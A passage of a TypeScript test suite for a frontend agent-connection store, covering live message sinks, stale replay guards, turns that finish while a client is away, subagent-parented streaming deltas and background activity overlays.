    const last = calls[calls.length - 1]!
    expect(last.isLive).toBe(true)
    expect(last.len).toBe(1) // the appended tool_call block
    expect(h.recordFrontendTurnTrace).toHaveBeenCalledWith(
      expect.objectContaining({
        phase: "first_content",
        contextKey: TAB,
        connectionId: "spawned-conn",
        eventSeq: 2,
        receivedAtMs: expect.any(Number),
        elapsedMs: expect.any(Number),
      })
    )
  })

  it("records a plan update as first content", async () => {
    const handlers = await connectOwner()
    h.actions!.registerLiveMessageSink(TAB, () => undefined)

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "plan_update",
      entries: [
        { content: "Inspect logs", priority: "medium", status: "in_progress" },
      ],
    })

    expect(h.recordFrontendTurnTrace).toHaveBeenCalledWith(
      expect.objectContaining({
        phase: "first_content",
        contextKey: TAB,
        connectionId: "spawned-conn",
        eventSeq: 2,
      })
    )
  })

  it("stops firing after the returned unregister runs", async () => {
    const handlers = await connectOwner()
    let count = 0
    const unregister = h.actions!.registerLiveMessageSink(TAB, () => {
      count += 1
    })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(count).toBe(1)

    unregister()
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(count).toBe(1) // no further fire
  })

  it("does not fire when a transition leaves liveMessage unchanged", async () => {
    const handlers = await connectOwner()
    let count = 0
    h.actions!.registerLiveMessageSink(TAB, () => {
      count += 1
    })

    // connecting → connected never touches liveMessage (stays null).
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(count).toBe(0)
  })

  it("replays the current liveMessage immediately when registering over a live connection", async () => {
    const handlers = await connectOwner()
    // Drive a live message with NO sink registered (e.g. before the panel's
    // registration effect, or a connection reused across a remount).
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "call_1",
      title: "Bash",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: "{}",
      raw_output: null,
    })

    // Registering now must replay the existing liveMessage once, immediately —
    // otherwise a paused stream (no further delta) would leave the message list
    // blank until the next change.
    const calls: Array<{ len: number; isLive: boolean }> = []
    h.actions!.registerLiveMessageSink(TAB, (lm, isLive) => {
      calls.push({ len: lm.content.length, isLive })
    })
    expect(calls).toHaveLength(1)
    expect(calls[0]!.isLive).toBe(true) // still prompting
    expect(calls[0]!.len).toBe(1) // the tool_call block already present
  })

  it("does not replay a retained completion over another runtime live turn", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "retained reply A",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })

    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    const replyB: LiveMessage = {
      id: "reply-b",
      role: "assistant",
      content: [{ type: "text", text: "live reply B" }],
      startedAt: 1_700_000_000_001,
    }
    runtimeActions.setExternalId(42, "sess-1")
    runtimeActions.setLiveMessage(42, replyB, true)
    let calls = 0

    try {
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          calls += 1
          runtimeActions.setLiveMessage(42, message, isLive)
          return true
        },
      })

      expect(calls).toBe(0)
      expect(
        useConversationRuntimeStore.getState().byConversationId.get(42)
          ?.liveMessage
      ).toBe(replyB)
    } finally {
      resetConversationRuntimeStore()
    }
  })

  it("mirrors to the sink BEFORE notifying connection key subscribers", async () => {
    const handlers = await connectOwner()
    const order: string[] = []
    h.actions!.registerLiveMessageSink(TAB, () => {
      order.push("sink")
    })
    const unsub = h.store!.subscribeKey(TAB, () => order.push("notify"))

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    unsub()

    // The runtime sink runs before the connection's key subscribers are notified
    // for the liveMessage-changing dispatch. (A benign follow-up dispatch that
    // leaves liveMessage unchanged may append another "notify" without re-firing
    // the sink — assert the ordering + single sink, not the total notify count.)
    expect(order[0]).toBe("sink")
    expect(order.filter((x) => x === "sink")).toHaveLength(1)
    expect(order.indexOf("sink")).toBeLessThan(order.indexOf("notify"))
  })

  it.each([
    { label: "ordinary", terminationSource: null },
    { label: "user-stop", terminationSource: "user_stop" as const },
  ])(
    "keeps settled $label replay content behind the stale reconnect guard",
    async ({ terminationSource }) => {
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
      })
      const handlers = latestAttachHandlers()
      const { useConversationRuntimeStore, resetConversationRuntimeStore } =
        await import("@/stores/conversation-runtime-store")
      resetConversationRuntimeStore()
      const runtimeActions = useConversationRuntimeStore.getState().actions
      runtimeActions.setExternalId(42, "sess-1")
      const settled: LiveMessage = {
        id: "settled",
        role: "assistant",
        content: [{ type: "text", text: "already persisted" }],
        startedAt: 1_700_000_000_000,
      }
      runtimeActions.setLiveMessage(42, settled, true)
      runtimeActions.completeTurn(42, settled)
      const originalAssistantId = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
        ?.localTurns.find((turn) => turn.role === "assistant")?.id
      expect(originalAssistantId).toEqual(expect.any(String))
      const { createLiveTranscriptStore, createLiveTranscriptFrameSink } =
        await import("@/stores/live-transcript-store")
      const transcriptStore = createLiveTranscriptStore()
      h.actions!.registerLiveSinks(TAB, {
        runtimeConversationId: 42,
        canonical: (message, isLive) => {
          runtimeActions.setLiveMessage(42, message, isLive)
          return (
            useConversationRuntimeStore.getState().byConversationId.get(42)
              ?.liveMessage === message
          )
        },
        transcript: createLiveTranscriptFrameSink(
          42,
          "spawned-conn",
          transcriptStore
        ),
      })

      try {
        act(() => {
          handlers.onReplay(
            [
              {
                connection_id: "spawned-conn",
                seq: 1,
                type: "status_changed",
                status: "prompting",
              },
              {
                connection_id: "spawned-conn",
                seq: 2,
                type: "content_delta",
                text: "already persisted",
              },
              {
                connection_id: "spawned-conn",
                seq: 3,
                type: "turn_complete",
                session_id: "sess-1",
                stop_reason: terminationSource ? "cancelled" : "end_turn",
                mark_awaiting_reply: false,
                ...(terminationSource
                  ? {
                      termination_source: terminationSource,
                      provider_turn_id: null,
                    }
                  : {}),
              },
            ],
            3
          )
        })

        expect(
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage
        ).toBeNull()
        expect(
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(42)
            ?.localTurns.filter((turn) => turn.role === "assistant")
            .map((turn) => ({ id: turn.id, blocks: turn.blocks }))
        ).toEqual([
          {
            id: originalAssistantId,
            blocks: [{ type: "text", text: "already persisted" }],
          },
        ])
        expect(
          useConversationRuntimeStore
            .getState()
            .byConversationId.get(42)
            ?.localTurns.find((turn) => turn.role === "assistant")?.outcome
        ).toBeUndefined()
        expect(transcriptStore.getConversation(42)).toBeNull()
        expect(
          h.store!.getConnection(TAB)?.acceptedCompletionMessageId
        ).toBeNull()
        expect(
          h.store!.getConnection(TAB)?.acceptedCompletionRuntimeConversationIds
        ).toBeNull()
      } finally {
        resetConversationRuntimeStore()
      }
    }
  )

  it("keeps a rejected replay settled when trailing connected arrives later", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const runtimeActions = useConversationRuntimeStore.getState().actions
    runtimeActions.setExternalId(42, "sess-1")
    const settled: LiveMessage = {
      id: "settled-split-replay",
      role: "assistant",
      content: [{ type: "text", text: "already persisted" }],
      startedAt: 1_700_000_000_000,
    }
    runtimeActions.setLiveMessage(42, settled, true)
    runtimeActions.completeTurn(42, settled)
    const originalAssistantId = useConversationRuntimeStore
      .getState()
      .byConversationId.get(42)
      ?.localTurns.find((turn) => turn.role === "assistant")?.id
    const { createLiveTranscriptStore, createLiveTranscriptFrameSink } =
      await import("@/stores/live-transcript-store")
    const transcriptStore = createLiveTranscriptStore()
    h.actions!.registerLiveSinks(TAB, {
      runtimeConversationId: 42,
      canonical: (message, isLive) => {
        runtimeActions.setLiveMessage(42, message, isLive)
        return (
          useConversationRuntimeStore.getState().byConversationId.get(42)
            ?.liveMessage === message
        )
      },
      transcript: createLiveTranscriptFrameSink(
        42,
        "spawned-conn",
        transcriptStore
      ),
    })

    try {
      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "spawned-conn",
              seq: 1,
              type: "status_changed",
              status: "prompting",
            },
            {
              connection_id: "spawned-conn",
              seq: 2,
              type: "content_delta",
              text: "already persisted",
            },
            {
              connection_id: "spawned-conn",
              seq: 3,
              type: "turn_complete",
              session_id: "sess-1",
              stop_reason: "end_turn",
              mark_awaiting_reply: false,
            },
          ],
          3
        )
      })
      expect(transcriptStore.getConversation(42)).toBeNull()

      act(() => {
        handlers.onReplay(
          [
            {
              connection_id: "spawned-conn",
              seq: 4,
              type: "status_changed",
              status: "connected",
            },
          ],
          4
        )
      })

      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.liveMessage).toBeNull()
      expect(
        runtime?.localTurns
          .filter((turn) => turn.role === "assistant")
          .map((turn) => ({ id: turn.id, blocks: turn.blocks }))
      ).toEqual([
        {
          id: originalAssistantId,
          blocks: [{ type: "text", text: "already persisted" }],
        },
      ])
    } finally {
      resetConversationRuntimeStore()
    }
  })
})

// #386: a phone backgrounds the page mid-reply and the reply finishes before it
// comes back. Its re-attach is answered with a snapshot (the gap is too long to
// replay) that carries no live message, or finds the connection gone; either way
// the turn's end and the rest of the reply never reach this client. The runtime
// store must hear of it before the panel settles the turn on the head it has.
describe("a turn that ended while this client was not listening", () => {
  const SESSION = "sess-1"
  let markTurnEndUnseen: ReturnType<typeof vi.spyOn>

  beforeEach(async () => {
    const { useConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    markTurnEndUnseen = vi.spyOn(
      useConversationRuntimeStore.getState().actions,
      "markTurnEndUnseen"
    )
  })

  afterEach(() => {
    markTurnEndUnseen.mockRestore()
  })

  /** An owner tab with a turn streaming; returns its attach handlers. */
  async function streamingOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", SESSION)
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: SESSION,
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "Line 1. ",
    })
    return handlers
  }

  /** The re-attach's answer after the socket came back. */
  function reattachSnapshot(
    handlers: AttachHandlers,
    status: "connected" | "prompting",
    eventSeq: number
  ) {
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      sessionId: SESSION,
      status,
      eventSeq,
    })
    hydrateSnapshot(handlers, {
      event_seq: eventSeq,
    } as unknown as LiveSessionSnapshot)
  }

  it("marks the session when the snapshot finds the turn over, before the panel hears of it", async () => {
    const handlers = await streamingOwner()
    // The panel settles the turn on the re-render that the notification of the
    // status leaving `prompting` triggers; the mark has to be in place by then.
    let markedWhenNotified: boolean | null = null
    const unsubscribe = h.store!.subscribeKey(TAB, () => {
      if (h.store!.getConnection(TAB)?.status === "prompting") return
      markedWhenNotified ??= markTurnEndUnseen.mock.calls.length > 0
    })

    reattachSnapshot(handlers, "connected", 157)
    unsubscribe()

    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(markTurnEndUnseen).toHaveBeenCalledTimes(1)
    expect(markTurnEndUnseen).toHaveBeenCalledWith(SESSION)
    expect(markedWhenNotified).toBe(true)
  })

  it("does not mark when the snapshot finds the turn still running", async () => {
    // Back before the reply finished: the snapshot's live message holds all of
    // it so far, and the turn's end arrives on the stream.
    const handlers = await streamingOwner()

    reattachSnapshot(handlers, "prompting", 84)

    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")
    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("does not mark a turn whose end arrived on the stream", async () => {
    const handlers = await streamingOwner()
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: SESSION,
      stop_reason: "end_turn",
      mark_awaiting_reply: false,
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // A later re-attach finds nothing new.
    reattachSnapshot(handlers, "connected", 5)

    expect(h.store!.getConnection(TAB)!.status).toBe("connected")
    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("marks the session when the re-attach finds the connection gone mid-turn", async () => {
    // Away long enough for the idle sweep to take the finished connection.
    const handlers = await streamingOwner()

    act(() => {
      handlers.onDetached("connection_gone")
    })

    expect(h.store!.getConnection(TAB)).toBeUndefined()
    expect(markTurnEndUnseen).toHaveBeenCalledTimes(1)
    expect(markTurnEndUnseen).toHaveBeenCalledWith(SESSION)
  })

  it("does not mark when the connection goes after its turn ended", async () => {
    const handlers = await streamingOwner()
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    act(() => {
      handlers.onDetached("connection_gone")
    })

    expect(markTurnEndUnseen).not.toHaveBeenCalled()
  })

  it("has the conversation read the reply from the transcript when it settles the turn", async () => {
    // The whole hand-off, through the real runtime store: the tab's session is
    // bound to this agent session and holds the head of the reply.
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { getFolderConversation } = await import("@/lib/api")
    const read = vi.mocked(getFolderConversation)
    read.mockClear()
    resetConversationRuntimeStore()
    const runtime = useConversationRuntimeStore.getState().actions
    const CONVERSATION = -5
    runtime.setExternalId(CONVERSATION, SESSION)
    runtime.setDbConversationId(CONVERSATION, 42)
    try {
      const handlers = await streamingOwner()
      h.actions!.registerLiveMessageSink(TAB, (liveMessage, isLive) =>
        runtime.setLiveMessage(CONVERSATION, liveMessage, isLive)
      )
      // What the panel does on the prompting → idle edge.
      const unsubscribe = h.store!.subscribeKey(TAB, () => {
        if (h.store!.getConnection(TAB)?.status === "connected") {
          runtime.completeTurn(CONVERSATION)
        }
      })

      reattachSnapshot(handlers, "connected", 157)
      unsubscribe()

      expect(read).toHaveBeenCalledWith(42, { tailTurns: 120 })
    } finally {
      // Also stops the read's retry schedule (this suite's read rejects).
      resetConversationRuntimeStore()
    }
  })
})

describe("out-of-turn wire guard + background activity", () => {
  async function mountOwnerConnection() {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("drops streaming deltas while the connection is not prompting (Bug-A guard)", async () => {
    const handlers = await mountOwnerConnection()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // Out-of-turn delta (the backend idle loop forwards these between turns):
    // must NOT graft onto a liveMessage. The next status_changed flushes the
    // streaming queue BEFORE the status dispatch, so the drop is exercised
    // deterministically with the pre-flip status still "connected".
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "out-of-turn garbage",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    // Prompting resets liveMessage to an empty shell; the dropped delta must
    // not appear in it.
    const afterPrompting = h.store!.getConnection(TAB)
    expect(afterPrompting?.liveMessage?.content ?? []).toEqual([])

    // In-turn delta flows normally (flushed by the next non-streaming event).
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "real reply",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })
    const conn = h.store!.getConnection(TAB)
    expect(conn?.liveMessage?.content).toEqual([
      { type: "text", text: "real reply" },
    ])
  })

  it("routes parented deltas into separate blocks and drops orphans (claude-agent-acp ≥0.63)", async () => {
    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    // The launching Agent tool call precedes its subagent's chunks on the
    // seq-ordered wire — required by the reducer's parent-presence gate.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_parent",
      title: "Agent",
      kind: "other",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    // main → sub → main within ONE flush window: the queue pre-coalescing
    // must not concatenate across attributions, and the reducer must produce
    // three separate text blocks.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "main ",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "sub report",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "main tail",
    })
    // Orphan: no such tool call in liveMessage → dropped entirely.
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "orphan noise",
      parent_tool_use_id: "toolu_unknown",
    })
    // Parented thinking lands as its own attributed block.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "thinking",
      text: "sub reasoning",
      parent_tool_use_id: "toolu_parent",
    })
    // Non-streaming event flushes the queue deterministically.
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })

    const conn = h.store!.getConnection(TAB)
    const content = conn?.liveMessage?.content ?? []
    const rendered = content.map((b) =>
      b.type === "text" || b.type === "thinking"
        ? { type: b.type, text: b.text, parent: b.parentToolUseId ?? null }
        : { type: b.type }
    )
    expect(rendered).toEqual([
      { type: "tool_call" },
      { type: "text", text: "main ", parent: null },
      { type: "text", text: "sub report", parent: "toolu_parent" },
      { type: "text", text: "main tail", parent: null },
      { type: "thinking", text: "sub reasoning", parent: "toolu_parent" },
    ])
  })

  it("merges consecutive same-parent deltas into one growing block", async () => {
    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "toolu_parent",
      title: "Agent",
      kind: "other",
      status: "in_progress",
      content: null,
      raw_input: null,
      raw_output: null,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "part one, ",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "part two",
      parent_tool_use_id: "toolu_parent",
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
    })
    const content = h.store!.getConnection(TAB)?.liveMessage?.content ?? []
    const texts = content.filter((b) => b.type === "text")
    expect(texts).toHaveLength(1)
    expect(texts[0]).toMatchObject({
      text: "part one, part two",
      parentToolUseId: "toolu_parent",
    })
  })

  it("background_activity mirrors outstanding, applies overlay turns, and notifies settled tasks", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    const { notifyDesktop } = await import("@/lib/desktop-notification")
    const notify = vi.mocked(notifyDesktop)
    notify.mockClear()
    const { getFolderConversation } = await import("@/lib/api")
    vi.mocked(getFolderConversation).mockClear()
    resetConversationRuntimeStore()
    // Bind the agent session id to a runtime conversation so the overlay
    // bridge can resolve it. Model the draft-started shape (the common QA
    // flow): the runtime session key is a virtual NEGATIVE id and the real
    // DB row id (42) is bound separately — the settle refetch must fetch
    // with 42, not the virtual key (which the backend would reject,
    // silently leaving the launch card frozen on its ack).
    const VIRTUAL = -9
    useConversationRuntimeStore
      .getState()
      .actions.setExternalId(VIRTUAL, "sess-1")
    useConversationRuntimeStore
      .getState()
      .actions.setDbConversationId(VIRTUAL, 42)

    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      turns: [
        {
          id: "bg-100-0",
          role: "assistant",
          blocks: [{ type: "text", text: "build finished cleanly" }],
          timestamp: "2026-07-07T03:47:08.000Z",
        },
      ],
      outstanding: 2,
      outstanding_tasks: [
        {
          task_id: "agent2",
          kind: "agent",
          tool_use_id: "toolu_02",
          description: "Survey the runners",
          started_at_ms: 1_000,
        },
        { task_id: "shell1", kind: "shell", started_at_ms: 2_000 },
      ],
      settled: [
        {
          task_id: "agent1",
          status: "completed",
          summary: 'Agent "Run pnpm build" finished',
          tool_use_id: "toolu_01",
          result: "Build succeeded (exit code 0).",
        },
      ],
      watermark: 4096,
    })

    // Outstanding count (sweep exemption + chip) and the per-task list.
    // The settlement also arms the "syncing results" bridge.
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(2)
    expect(h.store!.getConnection(TAB)?.backgroundSettleSyncingSince).toEqual(
      expect.any(Number)
    )
    expect(
      h.store!.getConnection(TAB)?.backgroundTasks.map((t) => t.task_id)
    ).toEqual(["agent2", "shell1"])

    // 2. overlay turn upserted into the runtime session — under the RUNTIME
    //    key (that's the session the panel renders).
    const session = useConversationRuntimeStore
      .getState()
      .byConversationId.get(VIRTUAL)
    expect(session?.backgroundTurns).toHaveLength(1)
    expect(session?.backgroundTurns[0]).toMatchObject({
      watermark: 4096,
      turn: { id: "bg-100-0" },
    })

    // 3. ONE OS notification for the batch. A single settled task still
    //    carries its summary; the redacted variant never does.
    expect(notify).toHaveBeenCalledTimes(1)
    expect(notify.mock.calls[0][0]).toBe("background_task")
    expect(notify.mock.calls[0][1].body).toContain(
      'Agent "Run pnpm build" finished'
    )
    expect(notify.mock.calls[0][1].redactedBody).not.toContain(
      'Agent "Run pnpm build" finished'
    )

    // 4. the settlement flips the launch card IN-MEMORY (no detail refetch):
    //    with no promoted card yet (it's mid-stream), it's queued under the
    //    runtime key by `tool_use_id` for COMPLETE_TURN to apply.
    expect(vi.mocked(getFolderConversation)).not.toHaveBeenCalled()
    expect(session?.pendingBackgroundSettlements).toEqual([
      {
        toolUseId: "toolu_01",
        taskId: "agent1",
        status: "completed",
        summary: 'Agent "Run pnpm build" finished',
        result: "Build succeeded (exit code 0).",
        interim: false,
      },
    ])

    // Accounting-only follow-up (work settles to zero): mirror updates, no
    // duplicate overlay entries, no extra notification.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      outstanding: 0,
      watermark: 4200,
    })
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(0)
    // Each event is the whole set: one that omits it lists nothing.
    expect(h.store!.getConnection(TAB)?.backgroundTasks).toEqual([])
    expect(
      useConversationRuntimeStore.getState().byConversationId.get(VIRTUAL)
        ?.backgroundTurns
    ).toHaveLength(1)
    expect(notify).toHaveBeenCalledTimes(1)
    // Accounting-only events keep the syncing bridge armed — the reaction
    // turn hasn't surfaced yet.
    expect(h.store!.getConnection(TAB)?.backgroundSettleSyncingSince).toEqual(
      expect.any(Number)
    )

    // The reaction turn arriving (turns-only event) disarms the bridge.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      turns: [
        {
          id: "bg-100-1",
          role: "assistant",
          blocks: [{ type: "text", text: "here is what the build produced" }],
          timestamp: "2026-07-07T03:47:12.000Z",
        },
      ],
      outstanding: 0,
      watermark: 4400,
    })
    expect(h.store!.getConnection(TAB)?.backgroundSettleSyncingSince).toBeNull()

    resetConversationRuntimeStore()
  })

  it("terminal background_activity requests a detail refetch with preserveLive when idle", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()

    const VIRTUAL = -10
    const actions = useConversationRuntimeStore.getState().actions
    actions.setExternalId(VIRTUAL, "sess-terminal")
    actions.setDbConversationId(VIRTUAL, 43)
    const refetchDetail = vi
      .spyOn(actions, "refetchDetail")
      .mockImplementation(() => {})

    const handlers = await mountOwnerConnection()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-terminal",
      turns: [
        {
          id: "grok-autonomous:terminal:assistant:0",
          role: "assistant",
          blocks: [{ type: "text", text: "terminal persisted reply" }],
          timestamp: "2026-08-19T00:00:00.000Z",
        },
      ],
      outstanding: 0,
      watermark: 512,
      detail_refetch: true,
    })

    expect(refetchDetail).toHaveBeenCalledWith(VIRTUAL, {
      preserveLive: true,
    })
    expect(
      useConversationRuntimeStore.getState().byConversationId.get(VIRTUAL)
        ?.backgroundTurns
    ).toMatchObject([
      {
        watermark: 512,
        turn: { id: "grok-autonomous:terminal:assistant:0" },
      },
    ])

    refetchDetail.mockRestore()
    resetConversationRuntimeStore()
  })

  it("hard-cap overlay eviction bypasses an earlier fold-refetch throttle", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()

    const VIRTUAL = -12
    const actions = useConversationRuntimeStore.getState().actions
    actions.setExternalId(VIRTUAL, "sess-overlay-eviction")
    actions.setDbConversationId(VIRTUAL, 45)
    const refetchDetail = vi
      .spyOn(actions, "refetchDetail")
      .mockImplementation(() => {})
    const handlers = await mountOwnerConnection()
    const turns = (start: number, count: number) =>
      Array.from({ length: count }, (_, offset) => {
        const index = start + offset
        return {
          id: `grok-autonomous:bg-${index}:assistant:0`,
          role: "assistant" as const,
          blocks: [{ type: "text" as const, text: `reply ${index}` }],
          timestamp: "2026-08-19T00:00:00.000Z",
        }
      })

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-overlay-eviction",
      turns: turns(0, 61),
      outstanding: 0,
      watermark: 1000,
    })
    expect(refetchDetail).toHaveBeenCalledTimes(1)

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-overlay-eviction",
      turns: turns(61, 240),
      outstanding: 0,
      watermark: 2000,
    })

    const entries = useConversationRuntimeStore
      .getState()
      .byConversationId.get(VIRTUAL)?.backgroundTurns
    expect(entries).toHaveLength(300)
    expect(entries?.[0]?.turn.id).toBe("grok-autonomous:bg-1:assistant:0")
    expect(refetchDetail).toHaveBeenCalledTimes(2)

    refetchDetail.mockRestore()
    resetConversationRuntimeStore()
  })

  it("hard-cap overlay eviction supersedes an in-flight detail refetch", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()

    const VIRTUAL = -14
    const actions = useConversationRuntimeStore.getState().actions
    actions.setExternalId(VIRTUAL, "sess-overlay-in-flight")
    actions.setDbConversationId(VIRTUAL, 47)
    const turns = (start: number, count: number) =>
      Array.from({ length: count }, (_, offset) => {
        const index = start + offset
        return {
          id: `grok-autonomous:in-flight-${index}:assistant:0`,
          role: "assistant" as const,
          blocks: [{ type: "text" as const, text: `reply ${index}` }],
          timestamp: "2026-08-19T00:00:00.000Z",
        }
      })
    actions.applyBackgroundActivity(VIRTUAL, turns(0, 300), 1000)
    useConversationRuntimeStore.setState((state) => {
      const current = state.byConversationId.get(VIRTUAL)!
      const byConversationId = new Map(state.byConversationId)
      byConversationId.set(VIRTUAL, { ...current, detailLoading: true })
      return { byConversationId }
    })
    const refetchDetail = vi
      .spyOn(actions, "refetchDetail")
      .mockImplementation(() => {})
    const handlers = await mountOwnerConnection()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-overlay-in-flight",
      turns: turns(300, 1),
      outstanding: 0,
      watermark: 2000,
    })

    const entries = useConversationRuntimeStore
      .getState()
      .byConversationId.get(VIRTUAL)?.backgroundTurns
    expect(entries).toHaveLength(300)
    expect(entries?.[0]?.turn.id).toBe(
      "grok-autonomous:in-flight-1:assistant:0"
    )
    expect(refetchDetail).toHaveBeenCalledTimes(1)

    refetchDetail.mockRestore()
    resetConversationRuntimeStore()
  })

  it("transcript reset clears overlays even when background_activity has no turns", async () => {
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()

